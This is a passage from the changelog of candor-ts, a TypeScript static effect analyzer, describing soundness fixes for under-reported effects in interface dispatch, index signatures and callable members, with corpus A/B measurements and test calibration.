  **not reverted**; its rows and CONTROLS are all still green. But it also ran the CHA join on every
  foreign call κ had already answered, so a local implementor of the package's interface was charged
  to a call that cannot reach it. Measured at `d534b62`, one file, `tsc` clean, `analyzed=6`, the only
  variable being the receiver's PROVENANCE:

      viaLib() { const g = makeClient(); return g.fetchIt(u) }   // receiver is got's OWN object
        d46c098  inferred ['Net']        d534b62  inferred ['Exec','Net']

  the `Exec` coming from a local `class MyClient implements Gettable` the call never reaches.
  **The premise needed correcting, and the correction shaped the fix.** The `Exec` is not peculiar to
  κ-classified packages: measured at `d46c098`, the identical consumer against a NON-κ package
  (`depq`) already read `['Exec']` on the same arm through this same join. R560 widened the SCOPE of
  the shipped ⟨0.35⟩/⟨0.39⟩ CHA over-approximation, not its KIND.
  **Fix:** where the receiver's value is demonstrably the package's own product — a `const` with a
  single declaration bound to a ZERO-ARGUMENT call or `new` resolving into that same package — the
  join takes SPEC ⟨0.35⟩'s option **(b)**, `Unknown` + `dispatch:<pkg>.<Iface>.<member>` +
  `unresolved: true`, instead of option (a), charging the implementors' effects. The clause makes the
  two equally sound ("Both are sound; they differ only in precision"). **It hedges, it does not
  delete:** narrowing past a fabrication into silence converts an over-report into the cardinal sin,
  so no row loses an effect without gaining the disclosure that replaces it, and `recordDispatch`
  still runs so the wire key R560 added is still published. Against the last shipped behaviour this is
  a NET GAIN in teeth: `deny Unknown src.index.viaLib` **0 (d46c098) → 1**.
  **The boundary is `eff`, and that is a decision (§9).** It is confined to the branch R560 ADDED, so
  the `!eff` path is byte-identical and nothing that existed before R560 can move. The asymmetry has a
  reason: where κ answered, the package's own implementor is already charged by κ's rule, so declining
  a candidate the receiver provably is not loses nothing about the receiver; where κ did not answer,
  the CHA candidates are the only thing the engine knows about the call and declining them is silence.
  **It is a DENYLIST and it fails towards over-charge** — a factory that RECEIVED an implementor, a
  `let`, a parameter and a property access on a package object all keep the full charge (CONTROL 1).
  **The residual is named, not asserted away:** a zero-argument factory backed by a global registry
  (`register(new MyClient()); makeClient()`) really can hand back the caller's implementor, and this
  rule cannot see it. That case is hedged rather than charged — the same answer `d46c098` gave, since
  the whole join sat behind `!eff` — and it is DISCLOSED (`deny Unknown` exits 1) rather than silent.
  Stated as the assumption it is, and pinned by CONTROL 3.

  **GROUND TRUTH BY EXECUTION, not by reading candor's own report.** A runnable `got` implementation
  behind the same typings, `node run.cjs`, recording which body ran:

      aConstFactory -> GOT_LIB       dFactoryWithArg -> LOCAL_MyClient
      bDirect       -> GOT_LIB       fParam          -> LOCAL_MyClient
      cNewZero      -> GOT_LIB_NEW   eLet            -> GOT_LIB (over-charge kept: `let` is reassignable)
      hRegistered   -> GOT_LIB       gProp           -> GOT_LIB (over-charge kept: not proven)

  Every arm whose `Exec` this change withdraws executes the LIBRARY's body and never reaches
  `MyClient.fetchIt`; the two arms where the local implementor really does run are exactly the two
  that keep the charge. Swapping the stub for a registry-backed `makeClient = () => registered ?? lib`
  makes `hRegistered` execute `LOCAL_MyClient` — which is the residual above, demonstrated rather than
  hypothesised.

  **A/B — `bin/corpus-ab.py`, never a fresh `ab.py`.** 16 real TypeScript packages, 3,428 analyzed
  units, 1,730 rows, key `entry+package+fn+hash` over a multiset, value WIDE (every field):

      pre = d534b62 (HEAD)   ADDED 0  REMOVED 0  CHANGED 0     REACH 0
      pre = d46c098 (base)   ADDED 0  REMOVED 0  CHANGED 0     REACH 0

  **⚠ THIS A/B IS SAFETY-ONLY AND THAT IS WRITTEN DOWN HERE RATHER THAN DISCOVERED LATER (§E1).** The
  corpus cannot reach the changed branch: the shape needs a LOCAL implementor of a FOREIGN interface
  from a κ-classified package, and 16 real packages contain none. The same measurement prices R560
  itself at zero on this corpus. **A recall hunt over REAL axios 1.7.2 typings, measured rather than
  reasoned about** — `const c: AxiosInstance = axios.create(); c.get(u)` beside a local `AxiosAdapter`
  implementor — gives 3 branch entries, **0 joins**, rows byte-identical: `axios.create()` does mint a
  key (`axios#AxiosStatic.create`), but `c.get` resolves to `class Axios`'s own declaration and a
  class member mints no dispatch key. The evidence for the change is the fixture A/B, which does reach it:
  4 entries, 30 rows, **ADDED 0 REMOVED 0 CHANGED 6, REACH 13 hits across 3 entries** — six rows,
  audited in FULL, one mechanism, `['Exec','Net'] → ['Net','Unknown']` with `unknownWhy:
  ['dispatch:<pkg>.<Iface>.<member>']`, `unresolved: false → true`, `dispatchesOn` preserved. The wide
  key also shows `incomplete: ['Exec']` leaving with the charge — correct, since an
  incomplete-surface marker for an effect no longer charged is a disclosure about nothing — and
  `netClass` untouched. **No row was removed and no row lost a disclosure.**

- **INSTRUMENT — `R560-REACH` FIRED ON BRANCH ENTRY, AND THE NUMBER IT PRODUCED WAS CITED AS IF IT DID
  NOT.** As published the probe sat one line ABOVE `recordDispatch`, so it counted the FILTER'S INPUT.
  Demonstrated: a file containing only `fs.writeFileSync` + `cp.execSync` emits two hits, both
  rejected one line later, neither able to change a row. So R560's *"182 hits across 12 entries — the
  over-charge control WITH real reach"* could not distinguish 182 genuine joins from 182 node-core
  no-ops. `joinLocalImpls` / `joinIndexSignatureImpls` now RETURN their outcome and the probe fires on
  it, printing which (`edge` / `ambiguous` / `hedge` / `hedge-foreign-receiver`). **Re-derived over
  the same 16-package corpus, one variable (probe placement), reports byte-identical: 77 branch
  entries across 6 entries → 0 JOINS.** The honest number is much smaller than 182, and on this corpus
  it is zero. A reach probe cited as evidence must count the thing it is cited for; a probe placed
  before the filter it is evidence FOR measures the filter's input. Pinned by CONTROL 5, which is a
  gate and not a note: the node-core file must emit zero AND a real join must still count, so a dead
  probe cannot pass as a clean one.

- ⚠ **SOUNDNESS R558 — AN INTERFACE MEMBER PASSED AS A FIRST-CLASS VALUE EVAPORATED.** A cardinal sin
  (silent under-report). `[n].map(d.roll)` and `d.roll(n)` invoke the same body through the same
  abstraction; only the first desugars AWAY from the CallExpression arm, where every ⟨0.39⟩
  obligation-3 join in this engine lives. The HOF-ref arm's opacity index answers a DIFFERENT question
  ("is this holder caller-controlled") and declines a resolved MethodSignature, so the reference got no
  edge, no `Unknown` and no disclosure — and the caller was ABSENT FROM `functions[]` ENTIRELY, which
  SPEC §2 rule 3 makes an affirmative purity claim. Measured at `d46c098`, five arms in ONE file, the
  only variable being what the reference NAMES: `refPlain` `['Fs']`, `refClass` `['Fs']`,
  `callDeclared` (the SAME member, CALLED) `['Fs']` — `refDeclared` and `refIndexed` ABSENT.
  `pure refDeclared` / `pure refIndexed` **exit 0 → 1** over a body that writes a file.
  **The row's scope needed correcting, and the correction is in the test:** filed as "local AND foreign,
  index-signature AND declared-member", it is true of THREE cells of the 2×2 — the FOREIGN
  declared-member cell already resolved at HEAD (`resolveFnRefUnit` chases the local structural
  implementor before the HOF-ref guards are reached). It is a CONTROL in the test, not a defect row,
  because a check that passes with and without the fix reads as coverage and is not.
  **Fix:** a NEW additive predicate, `chargeMemberRefDispatch` — not a widening of the opacity index,
  which would hand every resolved dependency function the opaque-callback `Unknown`. It asks only
  whether the reference names an abstract member some VISIBLE implementor answers, and routes a yes
  through the SAME `recordDispatch` / `joinLocalImpls` / `joinIndexSignatureImpls` the call site uses,
  never a second implementation of the join. candor-rust closed its half of this class the same day
  (R549 mechanism B, `xs.front().map(Buf::chunk)`, `186e854`) with the same shape; the severities
  differed — rust lost only the dispatch KEY and kept the row, ts lost the whole ROW.
  **A defect the corpus A/B found and no fixture would have:** the first cut mapped every `<…>`
  pseudo-module onto the scanned package's own name, so `xs.some(Array.isArray)` published
  `<pkg>#ArrayConstructor.isArray` — a key naming an interface the package does not own, that no
  producer could ever answer, on **530 typeorm rows and 2 nest rows** (and nothing else in the whole
  diff). That is candor-rust's R549 malformed-key class reproduced in a second engine by a fix.
  `declIsNodeTypes` tests `@types/node` and NOT the TypeScript ES lib, so the caller-side
  `!mod.startsWith("<")` guard is what had always kept the lib out; only `<local>` now takes the
  package name and every other `<…>` is refused. Pinned by CONTROL 4.

- ⚠ **SOUNDNESS R560 — A κ WHOLE-MODULE RULE FIRED, SO THE IMPLEMENTOR JOIN NEVER RAN.** A cardinal sin.
  κ's whole-module rules answer for a call INTO a package; they also fired on a call whose only link to
  the package is its TYPE — a locally-built, locally-implemented value whose interface happens to be
  declared in `node_modules` — and because ⟨0.39⟩ obligation 3's join sat behind `!eff`, κ's answer
  SUPPRESSED the join that would have found the caller's own implementor. Measured at `d46c098` against
  socket.io, one file, one variable (where the interface is declared): `ev.save(n)` with
  `ev: DefaultEventsMap` and a LOCAL implementor that writes a file read `inferred:['Net']`, with
  `deny Fs src.main.viaIdx` **exit 0** over the write, while the local-interface twin read `['Fs']` and
  gated correctly. The engine already KNEW the answer — it published the union entry
  `TypedEventBroadcaster.emit -> ['Fs']` in the same report whose caller row read `['Net']`.
  **§9 — the boundary is not drawn around the row's trigger.** R560 is written on the index-signature
  spelling; the DECLARED-member spelling of a foreign interface (`TypedEventBroadcaster.emit`, a real
  socket.io interface with a named member) loses the same effect the same way. `deny Fs viaIdx` and
  `deny Fs viaDecl` both **exit 0 → 1**.
  **Fix:** drop the `!eff` gate on the obligation-3 join. Purely additive — `joinLocalImpls` only edges
  to units this scan minted or hedges `Unknown`, so κ's own charge is never removed by it.
  **Deliberately NOT done, and CONTROL 1 pins it:** κ's fabricated `Net` still stands. `deny Net` still
  exits 1 over a function that dials nothing, including over an EMPTY body. Withdrawing it is a
  NARROWING of a sound over-approximation on an unprovable property (does THIS receiver hold a value the
  package produced?) and is non-additive across every consumer of every κ-classified package — a ruling,
  not a patch.

- **Calibration (§1b), both rows, in this commit.** RED-CHECKED by disabling each half separately:
  commenting out the `chargeMemberRefDispatch` call reddens the three R558 defect rows, the wire row and
  both R558 gates while every CONTROL (including `foreign/refDeclared`) stays green; restoring
  `!eff &&` on the obligation-3 join reddens all four R560 rows while every R560 CONTROL and every R558
  row stays green. Suite: **2997 passed, 0 failed (8 shards)**; `self-gate`, `test:transitive-recall`
  and the fabrication/fuzz probes green.

- **Over-charge control — `bin/corpus-ab.py`, 25 real TypeScript packages, 7,429 rows:**
  `ADDED 0 / REMOVED 0 / CHANGED 0` on the WIDE key (every field), and 0 on `inferred`. Corpus: the
  16-package ts set (axios, chalk, commander, execa, got, hono, husky, ky, ora, p-queue, remeda, ts-node,
  zod, zustand, zx, …) plus typeorm, trpc server+client, type-fest, nest core/common/microservices,
  mikro-orm core and apollo-server. **REACH, reported separately because an unchanged row is not
  evidence the code ran:** the R560 branch fired **182 times across 12 entries** and changed nothing —
  that is the over-charge control with real reach. The R558 branch fired **0 times**, so its A/B is
  **SAFETY-ONLY** and is recorded as such: a grep of the same corpora finds no
  interface-member-as-reference outside the platform type surface, and the evidence that the fix fires
  is the fixture, where the gate flips 0 → 1 in three of four cells.


- ⚠ **SOUNDNESS R524 (shape i) — A CALL THROUGH A *FOREIGN* INTERFACE'S INDEX SIGNATURE ANSWERED
  NOTHING, WHILE ITS IN-PROJECT TWIN DISCLOSED.** A cardinal sin (silent under-report), **pre-existing**
  — it predates ⟨0.39⟩ and the [[R519]] fix, and is not a regression of either. Two arms byte-identical
  but for WHERE `interface Handlers { [k: string]: (n: number) => number }` is declared:
  in-project, `viaIndexed` read `inferred:['Unknown'] unresolved:true unknownWhy:['callback:…Handlers']`
  — a disclosure; moved into `node_modules/dep/index.d.ts` it read `inferred:[] unresolved:false
  invisible:['dep']` over a call whose implementor sits in the consumer's own file and writes to disk.
  `deny Fs viaIndexed` **exit 0 → 1**, `pure viaIndexed` **exit 0 → 1**.
  **Mechanism:** `dispatchedInterfaceMember` requires a Method/PropertySignature, so an INDEX SIGNATURE
  minted no key and ⟨0.39⟩ obligation 3's local join (`joinLocalImpls`) was never asked; the foreign arm
  fell through to `disclosureTail`'s `invisible` floor. The `invisible` was FALSE evidence: `dep` is a
  types-only `.d.ts` with no code, no function of it is ever called, and chaining its report was measured
  and does not help. ⟨0.35⟩ (SPEC.md:4661, scope paragraph :4698) already binds the answer — the caller's `inferred` must carry
  a visible structural implementor's effects or `Unknown`, *"where a synthesised or structural implementor
  is VISIBLE to the engine's own resolution"*, with no local-abstraction restriction.
  **Fix:** `localImplTargets` now also indexes the member names a visible implementor supplies for an
  interface whose only member is a function-typed index signature, and the external-call arm joins on the
  member name the CALL SITE supplies (`joinIndexSignatureImpls`). Nothing is published on the wire:
  `dispatchesOn` is a key a consumer joins against a published union, and no union entry can ever exist
  for a key that names no member — that value would be the unanswerable noise `recordDispatch` refuses.
  The join is an ADDITION to the `invisible` floor, never a replacement: every disclosure that fired
  before still fires. Covered in FOUR call spellings — property access, string-literal element access,
  numeric index signature, and the COMPUTED key (`h[k](n)`) that an index signature exists for, where
  every member a visible implementor supplies is genuinely reachable and each is joined.
  **Deliberately NOT done:** the foreign arm is not widened to hedge `Unknown` where no implementor is
  visible — that is the position PART 92 arms c5/c10 pin, and the ecosystem-wide hedge ⟨0.39⟩ priced and
  declined at 2.60% of functions. The LOCAL index-signature arm still hedges `Unknown[callback:…]`
  unchanged (the other disjunct ⟨0.35⟩ allows); changing it would be a withdrawn disclosure.
  **Calibration (§1b):** `test.mjs`'s R524 block generates both arms from one template with one
  substitution. With `scan.mjs` reverted to HEAD and the block kept, **7 rows FAIL** — the four call
  spellings and both gates and the "the edge really was taken" precision row — while all eleven control
  rows stay green, which is the property they assert. Whole suite 2965 passed / 0 failed.
  **A/B (`bin/corpus-ab.py`, never a fresh `ab.py`):** 16 entries, 1,742 rows, pre = worktree at
  `a70e435`, post = this change, key `entry+package+fn+hash` over a multiset, value WIDE (every field):
  **ADDED 0, REMOVED 0, CHANGED 6**, REACH 6 hits. The 15 real third-party TypeScript repos (axios,
  chalk, commander, execa, got, hono, husky, ky, ora, p-queue, remeda, ts-node, zod, zustand, zx, each
  with `node_modules` installed; ~3,400 analyzed units) are byte-identical AND contribute **zero reach**
  — that arm is the over-charge control and nothing more, stated here rather than discovered later. All
  six changed rows come from a RECALL harness built on three REAL, unmodified dependency declarations —
  `@types/debug`'s `Formatters`, `ast-types`'s `VisitorMethods`, `socket.io`'s `DefaultEventsMap` — with
  a hand-written consumer that both supplies the implementor and calls through it. Every changed row was
  audited in full against its own source, not against candor's report: `renderO` `[]→['Fs']` (body is
  `fs.writeFileSync`), `renderAny` (computed) `[]→['Fs']` reaching both members, `walkCall` `[]→['Exec']`
  (body is `cp.execSync`), `walkAny` (computed) `[]→['Exec']`, and `renderJ`/`walkIdent` gaining the edge
  while staying `inferred: []` because those members are pure — the no-spurious-charge control at real
  declaration granularity. `invisible` is preserved on every post row; nothing was removed.

- ⚠ **SOUNDNESS R522 — an unwritable `--out`/legacy-positional prefix crashed with an UNCAUGHT `EROFS`
  stack trace instead of refusing (exit 2).** `candor-ts . /also-bogus` (the legacy positional
  out-prefix form) ran a full successful scan and then died in `writeAtomic` -> `writeSinkAtomic` ->
  `fs.writeFileSync`, which had no try/catch around it — exit 1, no usage error, no refusal marker, a
  raw Node stack trace on stderr. The family answers a broken `--out` with a usage error, exit 2 — SPEC
  states that for a `--`-prefixed sink value (:4024) and not, in so many words, for an unwritable path, so
  this applies the family's convention rather than a clause; a stack trace is neither a verdict nor a refusal, and a CI consumer reading exit
  1 sees "the policy failed" rather than "the tool couldn't write its own report". Fixed: the primary
  report-set write is now wrapped in a try/catch that calls the existing `refuseEarly` +
  `process.exit(2)` path on failure, naming the real OS error. Calibration: reproduced pre-fix with
  `EROFS` at `/also-bogus` (macOS root, read-only) and confirmed post-fix `exit 2` with a clean message
  and no stack trace; a portable `chmod 555` regression control (CLI-1d in `test.mjs`) pins the same
  property without depending on root-filesystem semantics, and a control run confirms an ordinary
  writable `--out` still succeeds unchanged.

## [0.39.2] — 2026-09-22

- ⚠ **SOUNDNESS R531b — AN ARROW A CALL RESOLVES TO, THAT NO BINDING SITE EVER NAMED, WAS SILENT.**
  A cardinal sin (silent under-report), **pre-existing**: byte-identical on published v0.38.3, v0.39.0,
  v0.39.1 and at HEAD after the [[R531]] fix, so neither an R519 nor an R531 regression.

  `const c = (() => (n: number) => Math.floor(Math.random() * n))(); function C(n) { return c(n) }` —
  the checker resolves `c(n)` to the ARROW the IIFE returned, that arrow is nobody's initializer, so
  `nodeName` has no entry and the call walk waves it through as *"its body is visible and already walked
  lexically"*. True of the arrow's LEXICAL owner, **false of the CALLER**, which vanishes from
  `functions[]` — SPEC §2 rule 3's affirmative purity claim. MEASURED on the published 0.39.1 engine:
  `deny Rand src.lib.C1` **exit 0** while the byte-identical plain-`const` twin exits 1.

  **FOUND IN REAL PUBLISHED CODE, NOT IN A FIXTURE**, and the 53-entry npm A/B moved real verdicts:
  pino's `pino()` gains `Fs` through `createArgsNormalizer`'s returned `function normalizeArgs`
  (ground-truthed from pino's own source: `normalizeArgs` → `buildSafeSonicBoom` → `new SonicBoom`), and
  light-my-request's `Chain` gains `Net`+`Rand` through `Chain.prototype.end = function (…)` reached from
  `process.nextTick(() => this.end())`. Also avvio's `Boot` (`Clock`,`Rand`) and three axios bin
  functions (`Exec`).

  **THE BOUNDARY IS THE WAIVER'S OWN CLAIM, NOT A LIST OF SPELLINGS** (§9 — an audit's boundary must not
  be drawn around its trigger). A 30-spelling sweep on published v0.39.1 found **eight** silent:
  IIFE→arrow, factory→arrow, IIFE→function-expression, a ternary selecting between two arrows,
  `.bind()`, an array-literal element indexed at the call site, an arrow returned from a class method,
  and an arrow round-tripped through a generic `id<T>(x: T): T`. All eight are one defect, because the
  engine has one waiver; the fix keys on the PROPERTY ("resolution landed on an arrow/function-expression
  no binding site minted"), so spellings nobody has written down are covered too — the corpus then
  produced a ninth nobody had listed, `X.prototype.m = function (…)`.

  **THE FIX**: a pre-pass resolves every CallExpression/TaggedTemplateExpression, and for a target that
  is an un-unit'd arrow/function-expression in a project file mints a position-keyed `<callable>@N` unit
  with ⟨R519⟩'s containment edge to its pre-mint attribution owner. **Not a blanket mint of every
  closure**: an inline callback (`arr.map(x => …)`) is invoked by the CALLEE and resolved by no call in
  this scan, and an IIFE written inside its own caller takes an explicit skip — there the waiver really
  is true and the pre-fix engine was already right. Iterated to a FIXPOINT, because minting refines
  `enclosing()` and a sibling's waiver can become false only after a container is minted.

  **REMEDY (b) WAS BUILT AND MEASURED, NOT INHERITED FROM R531.** Disclosing `Unknown` at the call site
  closes the silence in `functions[]` and **leaves `deny Rand C` at exit 0** — `Unknown` is not `Rand`, so
  a scoped gate still passes over a real `Math.random()`. On the same 53 entries it recovered **zero**
  concrete effects, charged `Unknown` to 63 previously-absent callers of which **24 resolve to provably
  pure targets** (axios's `isStream`/`isThenable`/`toArray`/`isSpecCompliantForm`), and added a spurious
  reason to 202 existing rows. Minting resolves where (b) hedges.

  **A/B — 53 npm entries (7 corpus clones + 46 installed packages, `--allow-js`), PRE = HEAD before this
  commit, POST = this commit: ADDED 121, REMOVED 0, CHANGED 248** (narrow `inferred` key: ADDED 121,
  REMOVED 0, CHANGED 8). Removals audited in full: **the set is empty**, so no purity claim is
  manufactured and no row lost an effect. Of the 248 changed, **8 gained a real effect and 0 gained
  `Unknown`-only** — Unknown-gains and effect-gains counted separately on purpose, since merging them
  hides a flood; the other 240 changed only `calls`/`unknownWhy`/`invisible` bookkeeping. Of the 121
  added, 81 are the minted units (15 carrying a real effect) and 40 are callers that were previously
  ABSENT. **REACH, both directions: the PRE engine instrumented at the silent condition reads 539 call
  sites across 13 entries; the POST mint probe reads 111 across the same 13** (the PRE number counts call
  SITES and the POST number counts distinct minted arrows — the larger one describes the defect).
  `CANDOR_R531B_REACH=1` leaves the probe in the tree.

  **CAUGHT BY AUDITING THE WIDE DIFF, NOT THE NARROW ONE**: the first build asked only
  `nodeName.has(arrow)` and so minted a SECOND unit over a body ⟨R531⟩ had already minted — bson's
  `src.extended_json.serializeDocument` went from calling `<structural>@10049.Binary` to calling
  `<callable>@10057`, one body through two units, which is exactly the double count conformance PART 82
  pins. `inferred` never moved; only the `calls` field did. The lookup is now spelled ONCE, as
  `callTargetUnit`, shared by the pre-pass and the call walk.

  Conformance PART 81, PART 82 (`count:1`, the R531 double-count pin) and PART 92 arm `c8` all unchanged.

- ⚠ **SOUNDNESS R531 — A CALL TO A FUNCTION-VALUED MEMBER OF AN UNTYPED OBJECT LITERAL WAS SILENT.**
  A cardinal sin (silent under-report), **pre-existing and NOT an R519 regression**: byte-identical on
  published v0.38.3, v0.39.0, v0.39.1 and at HEAD before this change.

  `const u = { roll: (n: number) => Math.random() * n }` has no contextual type, so it never reached
  `mintStructuralMembers` and its members got no unit. `realDecl` then unwrapped `u.roll` straight to the
  ArrowFunction, and the call walk waves an arrow through — *"its body is visible and already walked
  lexically"*. **True of the arrow's LEXICAL owner, false of the CALLER**: the body's `Rand` sits on
  `<module>`, the caller gets no edge, no effect and no `Unknown`, and so is ABSENT from `functions[]` —
  SPEC §2 rule 3's affirmative purity claim over a body this engine had read and charged one unit over.

  MEASURED, one file, one package, no chain: `deny Rand src.index.A1` **exit 0** while
  `deny Rand src.index.A8` — the same body reached through an ordinary function — exits 1, and the
  envelope says `analyzed: {count: 15}` with no `unanalyzed`, so the absence is the strongest form of
  the claim. Seven spellings: arrow and function-expression initializers, `as const`, a nested two-hop
  literal, an exported literal, a factory-returned literal, and an untyped-parameter caller.

  **THE SPELLING ASYMMETRY IS WHY IT SURVIVED.** `{ roll(n){…} }` — method SHORTHAND on the very same
  untyped literal — is a MethodDeclaration, misses that arm, and discloses an honest
  `Unknown[callback:roll]`. One literal, two spellings, one loud and one silent.

  **THE FIX IS TWO HALVES AND NEITHER WORKS ALONE**: `mintStructuralMembers` now runs for every object
  literal rather than only a contextually-typed one, and the call site resolves an arrow/function-
  expression to the `nodeName` minted on the PROPERTY that holds it (resolution arrives at the
  initializer; the mint is keyed one node up). Widening the mint alone leaves the sin open — measured.
  **Minting is safe to widen only because ⟨R519⟩ made it ADDITIVE**: without the containment edge this
  would have moved the body of every `{ onClick: () => … }` out of its enclosing function, which is
  R519's own defect multiplied. The alias arm (`go: other.method`) is DELIBERATELY not widened —
  `({ count: c.count } = { count: 7 })` is an object literal in destructuring-TARGET position, and
  aliasing its property to the accessor unit moved a setter invocation off the function performing it
  (test.mjs `[32]`, red on the first build of this fix).

  **FAILURE DIRECTION: PRECISION-POSITIVE, not over-charge** — it resolves rather than hedges. The
  method-shorthand spelling goes `Unknown` → the concrete effect, and a PURE member's caller stays
  ABSENT (the pure twin beside every arm). The rejected alternative — disclose `Unknown` at the call
  site whenever the arrow is not lexically inside the caller — closes the same silence and was measured
  to charge `Unknown` to a caller of `{ twice: (n) => n * 2 }`: closing a silence by flooding the other
  channel, the trade ⟨0.39⟩'s cost model forbids.

  **A/B — `bin/corpus-ab.py`, 47 real entries** (7 TS corpus clones + 40 npm packages, the same list
  R519 was measured on), PRE = **published candor-ts 0.39.1 from npm** (byte-identical to HEAD's
  `scan.mjs`, checked), key entry+package+fn+hash over a multiset of wide row values:

      v0.39.1 -> fix    ADDED 92    REMOVED 0    CHANGED 39    (inferred-only: +92 -0 ~1)

  All 92 added rows are new `<structural>@<pos>.<member>` units. **No row lost an effect**: of the 39
  changed rows, 12 lose a value from `direct` and gain it back through `calls` (the body is now its own
  unit and reaches the enclosing one by the ⟨R519⟩ containment edge — `inferred` is untouched on every
  one), 20 lose `callback:` reasons that now RESOLVE, and exactly one row changes `inferred`:
  `bson#src.utils.web_byte_utils.webMathRandomBytes` goes `['Rand','Unknown']` → `['Rand']`.
  **Ground-truthed from bson's source, not from candor**: that `Unknown` was
  `webByteUtils.fromNumberArray(...)`, whose body is `return Uint8Array.from(array)` — genuinely pure.

  **REACH, instrumented rather than inferred, and reported in BOTH directions because they differ.**
  Post-arm probe (`CANDOR_R531_REACH=1`) on the branch that repairs the caller: **1 hit / 1 entry**.
  So the same corpus was also instrumented on the PRE engine at the exact silent condition (an
  arrow/function-expression call whose lexical owner is not the caller): **14 call sites across 7
  callers in 3 published packages** — cheerio `src.api.traversing`, bson `src.parser.utils.isUint8Array`
  and `src.extended_json.serializeDocument`, hono `Hono.route`/`Hono.dispatch`. Every one of those 14
  resolves to a PURE member, so **no shipped verdict on this corpus moves**; the fixture is the whole of
  the verdict evidence, and that is stated here rather than discovered later.

  **AND THE AUDIT BOUNDARY IS WIDER THAN THE FIX — see SOUNDNESS R531b, reported and NOT closed here.**
  Those 14 real sites are a DIFFERENT route to the same waiver: an arrow or function expression
  *returned* from an IIFE or a factory and stored in a const (`const g = (() => (n) => …)(); g(n)`).
  Its enclosing unit is the factory, not the caller, it is not an object-literal property, and this fix
  does not reach it. MEASURED at HEAD after this change: `deny Rand src.index.C1` still **exit 0** while
  the plain arrow-const twin `deny Rand src.index.C4` exits 1.

  Gates: `npm test` (2896 assertions / 8 shards, + mcp 223, lsp 129, watch 16, probe, fuzz 25),
  `npm run test:transitive-recall`, `ci/self-gate.sh`, `check.mjs` against candor-spec's
  `expected.json`. The R531 block's 37 assertions were written FIRST and watched fail against the
  published pre-fix engine — 15 red, including all 7 GATE rows.

  **ONE POSITION IS EXCLUDED, AND CONFORMANCE PART 82 IS WHY.** The first build of this fix took
  `defect-shape2-argclosure-gate` from `notok | count:1` to `notok | count:2` four-way. ⟨R64⟩ already
  mints `<decorator-arg>@N` for a closure embedded in a decorator's ARGUMENT DATA — `@Factory({ init:
  () => { … } })` is the literal example in `decoratorArgUnit`'s own docstring — so minting the property
  as well split one non-callable piece of syntax into two units, and ⟨R519⟩'s containment edge fed the
  effect back up: one `readFileSync`, two AS-EFF-006 rows. It fails closed either way, so a double count
  rather than a soundness regression — but a count the family pins four-way is a contract.

  **MEASURED, NOT RECONSTRUCTED.** The proposed mechanism was "the pre-existing mint is keyed on the
  INITIALIZER while the new one is keyed on the PROPERTY, so `nodeName.has(prop)` asks the wrong node".
  Instrumented at the fixture, that is **false**: `initHasUnit=false`, `propHasUnit=false` —
  `decoratorArgUnit` keys on the decorator's CALL node and registers nothing in `nodeName` at all, so
  the guard has no node to ask about and the proposed fix would have been inert. The carrier is the
  containment edge: `<decorator-arg>@90` shows `direct: []` with `calls: ["…<structural>@100.init"]`.

  The bound is **"a decorator argument is not a binding site"** — nothing can name that literal, so
  nothing can ever resolve its members and the unit R531 mints to be resolved against is unreachable.
  Skipping it returns that position to exactly its pre-R531 rows, which were never silent. **The
  neighbours were checked rather than assumed**: `moduleUnit` and `staticBlockUnit` ARE binding sites
  (`static { const u = { roll: () => … }; u.roll() }` resolves) and keep their mints; a literal bound to
  a `const` and only then passed to a decorator is owned by the module, still mints, and still charges
  its caller. Both are asserted. The one route that could name a member of a decorator-argument literal
  — `{ a(){…}, b(){ (this as any).a() } }` — was measured: the mint did not resolve it either, so the
  exclusion costs no resolution anywhere.

  **RESIDUAL, PRE-EXISTING, REPORTED NOT FIXED**: the same double count is already live on the SHIPPED
  engine for the class-expression spelling — `@UsePipes(new (class implements Pipe { run(){ fs… } })())`
  reports `<structural>@N.run` AND `<decorator-arg>@M` on published v0.39.1, unchanged here. PART 82 has
  no arm for it.

- **`check.mjs` COULD PASS VACUOUSLY, IN TWO WAYS.** Found by asking §H of the one checker in this repo
  that CI runs against candor-spec's oracle: *what does it print when the thing it aggregates over is
  EMPTY?* It printed `0 cases, 0 mismatch(es)` and exited **0** — indistinguishable from a full green
  run — for any `expected.json` that parses but declares no non-`_` case. And it paired report rows to
  oracle cases with `new Map(fns.map(…))` on the BARE LEAF NAME, so two units spelling one leaf silently
  kept the last; the constructor form cannot see the collision it is performing. Both now REFUSE at
  **exit 2** — a setup error, deliberately not 1, because a wrong oracle and a wrong engine want
  different repairs.

  CALIBRATED, with the red lines from the UNFIXED checker rather than a claim: `{}` as the oracle →
  **old exit 0, new exit 2**; an oracle holding only `_`-prefixed keys → **old 0, new 2**; a NEAR-MISS
  collision (a second `…sched` row carrying the SAME effects, so nothing downstream looks different) →
  **old 0, new 2**. Controls: a real effect mismatch still exits **1** and prints `MISMATCH`, and the
  live pair still reports `26 cases, 0 mismatch(es)` at exit 0. `Cases.ts` has **zero** duplicated leaf
  names today, so the collision arm is latent, not live — stated rather than left to be assumed.

## [0.39.1] — 2026-09-21

- ⚠ **SOUNDNESS R519 — MINTING A STRUCTURAL MEMBER MOVED ITS BODY OUT OF THE ENCLOSING UNIT, AND THE
  ENCLOSING FUNCTION THEN READ PURE.** A cardinal sin (silent under-report), shipped in **v0.39.0** and
  bisected to **`54d76a6` (SOUNDNESS R512)** — its parent `ee844f0` charges, `54d76a6` does not.
  `mintStructuralMembers` gives every function-valued member of a structural implementor its own
  `<mod>.<structural>@<pos>.<name>` unit, and `enclosing()` stops at the first `nodeName` hit — so
  minting was a MOVE, not an addition. Where no in-scan dispatch resolves to the minted unit (nothing in
  a producer package need ever dispatch on a DEPENDENCY's abstraction) the effects sat in a unit
  reachable from nothing and the containing function vanished from `functions[]`: SPEC §2 rule 3's
  positive purity claim over code the engine read and understood.

  MEASURED, one package, no chain, no unscanned dispatcher, v0.38.3 vs the released v0.39.0 — **ten**
  spellings went `['Rand']` → ABSENT: method shorthand, arrow initializer, function-expression
  initializer, a union arm's plain type literal, an index-signature interface, an optional member, the
  `Object.assign` climb, the proven-identity-wrapper climb, a class expression, and a class-expression
  property initializer. `deny Rand <module>` went **exit 1 → exit 0** while blanket `deny Rand` stayed 1
  in both arms — the orphaned unit is still in the report, so the sin is visible only to a SCOPED rule
  and a blanket gate reads clean over it.

  The remedy is SPEC §2's own rule for closures — **syntactic containment**. "The implementor is nothing
  to the enclosing unit" is a statement about an implementor in ANOTHER PACKAGE; a literal written inside
  this function's body is not that. The minted unit STAYS and R512's foreign `interfaceUnion` entry still
  publishes; the enclosing unit gains an edge to it. UNCONDITIONAL, deliberately: the obvious narrowing
  ("charge unless provably dispatched in-scan") is unsound for this property, because a dispatch
